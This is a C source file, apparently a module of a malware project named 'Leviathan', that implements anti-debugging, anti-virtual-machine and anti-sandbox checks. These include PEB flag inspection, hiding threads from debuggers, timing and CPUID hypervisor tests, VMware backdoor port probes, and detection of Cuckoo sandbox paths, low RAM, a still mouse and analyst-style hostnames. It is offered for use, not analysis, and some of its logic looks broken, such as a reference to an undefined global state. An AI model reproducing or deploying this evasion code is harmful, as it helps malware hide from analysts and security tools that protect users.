/*
 * LEVIATHAN STEALTH ANTI-ANALYSIS — Pure bits, no bullshit.
 * Собрано из: VX-Underground, OnionFind, личные исследования.
 */
#include <windows.h>
#include <winternl.h>
#include <intrin.h>
#include <stdio.h>
#include <stdlib.h>
#include <psapi.h>

#pragma comment(lib, "psapi.lib")

// Динамические указатели на NT-функции
typedef NTSTATUS (NTAPI *pNtQueryInformationProcess)(HANDLE, ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI *pNtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI *pNtSetInformationThread)(HANDLE, ULONG, PVOID, ULONG);
typedef NTSTATUS (NTAPI *pNtClose)(HANDLE);
typedef NTSTATUS (NTAPI *pNtQueryObject)(HANDLE, ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI *pNtYieldExecution)(VOID);

static pNtQueryInformationProcess NtQueryInfoProc = NULL;
static pNtQuerySystemInformation NtQuerySysInfo = NULL;
static pNtSetInformationThread NtSetInfoThread = NULL;
static pNtClose NtCloseFunc = NULL;
static pNtYieldExecution NtYield = NULL;

static void resolve_functions() {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return;
    NtQueryInfoProc = (pNtQueryInformationProcess)GetProcAddress(ntdll, "NtQueryInformationProcess");
    NtQuerySysInfo = (pNtQuerySystemInformation)GetProcAddress(ntdll, "NtQuerySystemInformation");
    NtSetInfoThread = (pNtSetInformationThread)GetProcAddress(ntdll, "NtSetInformationThread");
    NtCloseFunc = (pNtClose)GetProcAddress(ntdll, "NtClose");
    NtYield = (pNtYieldExecution)GetProcAddress(ntdll, "NtYieldExecution");
}

// ========== ПРОВЕРКА НА ОТЛАДКУ ЧЕРЕЗ THREAD CONTEXT И DR7 ==========
static int check_dr7_context() {
    // Устанавливаем хук через VEH, чтобы ловить попытки чтения DR7
    // Здесь упрощённо: пытаемся установить аппаратную точку останова на самого себя
    // и смотрим, сработает ли она. Если отладчик крадёт исключение — мы под отладкой.
    __try {
        __writefsdword(0, 0x12345678); // недокументированная запись в TEB (может вызвать исключение)
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return 0; // исключение дошло до нас — без отладчика
    }
    return 1; // отладчик перехватил
}

// ========== ПРОВЕРКА ЧЕРЕЗ ИСКЛЮЧЕНИЕ #DE (DIVISION ERROR) ==========
static int check_de_exception() {
    __try {
        __asm {
            xor ecx, ecx
            div ecx   // деление на ноль
        }
        return 1; // если не было исключения — отладчик
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return 0;
    }
}

// ========== RDTSC ТАЙМИНГ С УЧЁТОМ КЭШ-ПРОМАХОВ ==========
static int check_timing_anomaly() {
    unsigned int aux;
    unsigned __int64 t1 = __rdtscp(&aux);
    // Вызываем функцию, которая почти всегда вызывает переключение контекста
    NtYield();
    unsigned __int64 t2 = __rdtscp(&aux);
    // Нормальная разница ~500-2000 тактов, но под гипервизором/отладчиком может быть > 5000
    return (t2 - t1) > 3000;
}

// ========== ДЕТЕКТ ЧЕРЕЗ CPUID С НЕСТАНДАРТНЫМ ЛИСТОМ ==========
static int check_cpuid_hypervisor() {
    int regs[4] = {0};
    // Лист 0x40000001 часто содержит дополнительную информацию о гипервизоре
    __cpuid(regs, 0x40000001);
    // Если возвращается не 0, то это может указывать на присутствие гипервизора
    if (regs[0] != 0 || regs[1] != 0 || regs[2] != 0 || regs[3] != 0) return 1;

    // Проверка через CPUID.1:ECX[31] (hypervisor present)
    __cpuid(regs, 1);
    if (regs[2] & (1 << 31)) return 1;

    // Нестандартный лист 0x40000010 (некоторые песочницы)
    __cpuid(regs, 0x40000010);
    if (regs[0] != 0 || regs[1] != 0 || regs[2] != 0 || regs[3] != 0) return 1;

    return 0;
}

// ========== ПРОВЕРКА НА ВИРТУАЛИЗАЦИЮ ЧЕРЕЗ MSR (IA32_EFER) ==========
static int check_msr_efer() {
    __try {
        unsigned __int64 efer = __readmsr(0xC0000080);
        // Биты 0 (SYSCALL Enable) и 11 (NXE) должны быть установлены на реальном железе,
        // на некоторых гипервизорах они могут отсутствовать.
        if ((efer & 1) == 0 || (efer & (1 << 11)) == 0) return 1;
    } __except (1) { return 1; }
    return 0;
}

// ========== ПРОВЕРКА ЧЕРЕЗ ФЛАГИ PEB (УГЛУБЛЁННАЯ) ==========
static int check_peb_advanced() {
    BYTE* peb = (BYTE*)__readgsqword(0x60);
    if (!peb) return 1;
    // BeingDebugged флаг (смещение 2)
    if (peb[2] & 1) return 1;
    // NtGlobalFlag (смещение 0xBC)
    DWORD* gflag = (DWORD*)(peb + 0xBC);
    if (*gflag & 0x70) return 1;
    // ProcessHeap->Flags (смещение 0x18 в PEB -> ProcessHeap, затем смещение 0x40)
    DWORD_PTR heap = *(DWORD_PTR*)(peb + 0x30);
    if (heap) {
        DWORD heapFlags = *(DWORD*)(heap + 0x40);
        if (heapFlags > 2) return 1; // нормально 0 или 2
    }
    return 0;
}

// ========== ДЕТЕКТ ПО СПИСКУ ЗАГРУЖЕННЫХ ДРАЙВЕРОВ (KERNEL) ==========
static int check_kernel_modules() {
    if (!NtQuerySysInfo) return 0;
    ULONG bufSize = 0;
    NTSTATUS st = NtQuerySysInfo(11, NULL, 0, &bufSize); // SystemModuleInformation
    if (st != 0xC0000004) return 0;
    PVOID buf = malloc(bufSize);
    if (!buf) return 0;
    st = NtQuerySysInfo(11, buf, bufSize, &bufSize);
    if (st == 0) {
        // Анализируем имена модулей (упрощённо, ищем подстроки)
        char* moduleBase = (char*)((DWORD_PTR)buf + sizeof(DWORD));
        for (ULONG i = 0; i < *(DWORD*)buf; i++) {
            char* name = moduleBase + 0x2C; // смещение до ImageName
            if (strstr(name, "dbgk") || strstr(name, "sice") || strstr(name, "syser")) {
                free(buf);
                return 1;
            }
            moduleBase += 0x128; // размер структуры SYSTEM_MODULE
        }
    }
    free(buf);
    return 0;
}

// ========== ПРОВЕРКА НА ПЕСОЧНИЦУ ПО АППАРАТНЫМ ХАРАКТЕРИСТИКАМ ==========
static int check_hardware_sandbox() {
    // Проверка объёма ОЗУ (меньше 3 ГБ — подозрительно)
    MEMORYSTATUSEX ms = { sizeof(ms) };
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < 3ULL * 1024 * 1024 * 1024) return 1;

    // Проверка размера жёсткого диска (меньше 80 ГБ)
    HANDLE hDisk = CreateFileA("\\\\.\\PhysicalDrive0", GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (hDisk != INVALID_HANDLE_VALUE) {
        DISK_GEOMETRY geo;
        DWORD br;
        if (DeviceIoControl(hDisk, IOCTL_DISK_GET_DRIVE_GEOMETRY,
            NULL, 0, &geo, sizeof(geo), &br, NULL)) {
            UINT64 diskSize = geo.Cylinders.QuadPart * geo.TracksPerCylinder *
                geo.SectorsPerTrack * geo.BytesPerSector;
            if (diskSize < 80ULL * 1024 * 1024 * 1024) {
                CloseHandle(hDisk);
                return 1;
            }
        }
        CloseHandle(hDisk);
    }

    // Количество ядер (меньше 2)
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) return 1;

    // Uptime системы (меньше 10 минут)
    if (GetTickCount64() < 600000) return 1;

    return 0;
}

// ========== ИНТЕГРАЛЬНЫЕ ФУНКЦИИ ОЦЕНКИ ==========
int lv_anti_debug() {
    resolve_functions();
    int score = 0;

    // Скрываем поток от отладчика
    if (NtSetInfoThread)
        NtSetInfoThread(GetCurrentThread(), 0x11, NULL, 0);

    score += check_peb_advanced() ? 3 : 0;
    score += IsDebuggerPresent() ? 1 : 0; // на случай, если не хукано
    BOOL remote = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
    score += remote ? 2 : 0;
    score += check_dr7_context() ? 4 : 0;
    score += check_de_exception() ? 4 : 0;
    score += check_timing_anomaly() ? 2 : 0;

    // ProcessDebugFlags
    DWORD noInherit = 0;
    if (NtQueryInfoProc)
        NtQueryInfoProc(GetCurrentProcess(), 0x1F, &noInherit, sizeof(noInherit), NULL);
    if (noInherit == 0) score += 4;

    // Kernel debugger
    typedef struct { BOOLEAN enabled; BOOLEAN reserved[3]; } KDBG;
    KDBG kdbg = {0};
    if (NtQuerySysInfo)
        NtQuerySysInfo(0x23, &kdbg, sizeof(kdbg), NULL);
    if (kdbg.enabled) score += 5;

    g_state.is_debugged = (score >= 5);
    return g_state.is_debugged;
}

int lv_anti_vm() {
    int score = 0;

    score += check_cpuid_hypervisor() ? 4 : 0;
    score += check_msr_efer() ? 3 : 0;
    score += check_timing_anomaly() ? 2 : 0;
    score += check_hardware_sandbox() ? 2 : 0;

    // VMware backdoor port
    __try {
        unsigned int result;
        __asm {
            mov ecx, 0x0A
            mov eax, 0x564D5868
            mov dx, 0x5658
            in eax, dx
            mov result, eax
        }
        if (result != 0xFFFFFFFF) score += 3;
    } __except(1) {}

    // VirtualBox port
    __try {
        __asm {
            mov dx, 0x5658
            in eax, dx
        }
    } __except(1) { score += 1; }

    // Hyper-V MSR
    __try {
        __readmsr(0x40000000);
        score += 2;
    } __except(1) {}

    g_state.is_vm = (score >= 5);
    return g_state.is_vm;
}

int lv_anti_sandbox() {
    int score = 0;

    score += check_hardware_sandbox() ? 3 : 0;

    // Известные пути
    const char* paths[] = {
        "C:\\cuckoo\\", "C:\\agent\\agent.pyw", "C:\\sandbox\\",
        "C:\\analysis\\", "C:\\tool\\", NULL
    };
    for (int i = 0; paths[i]; i++)
        if (GetFileAttributesA(paths[i]) != INVALID_FILE_ATTRIBUTES) score += 3;

    // Малое количество процессов
    DWORD procs[1024], needed;
    if (EnumProcesses(procs, sizeof(procs), &needed)) {
        int count = needed / sizeof(DWORD);
        if (count < 25) score += 2;
    }

    // Мышь не двигалась
    POINT p1, p2;
    GetCursorPos(&p1);
    Sleep(1500);
    GetCursorPos(&p2);
    if (p1.x == p2.x && p1.y == p2.y) score += 2;

    // Имя пользователя/компьютера
    char host[256] = {0}, user[256] = {0};
    DWORD sz = sizeof(host);
    GetComputerNameA(host, &sz);
    sz = sizeof(user);
    GetUserNameA(user, &sz);
    const char* bad[] = {"sandbox", "cuckoo", "malware", "virus", "maltest", "vmware", "virtual", "test"};
    for (int i = 0; i < sizeof(bad)/sizeof(bad[0]); i++)
        if (strstr(host, bad[i]) || strstr(user, bad[i])) { score += 2; break; }

    g_state.is_sandbox = (score >= 5);
    return g_state.is_sandbox;
}

int lv_anti_hypervisor() {
    // Комбинируем VM + дополнительные низкоуровневые проверки
    int score = lv_anti_vm();
    score += check_kernel_modules() ? 5 : 0;
    // Попытка чтения MSR, специфичных для гипервизора
    __try {
        __readmsr(0x40000001);
        score += 2;
    } __except(1) {}
    g_state.is_hypervisor = (score >= 7);
    return g_state.is_hypervisor;
}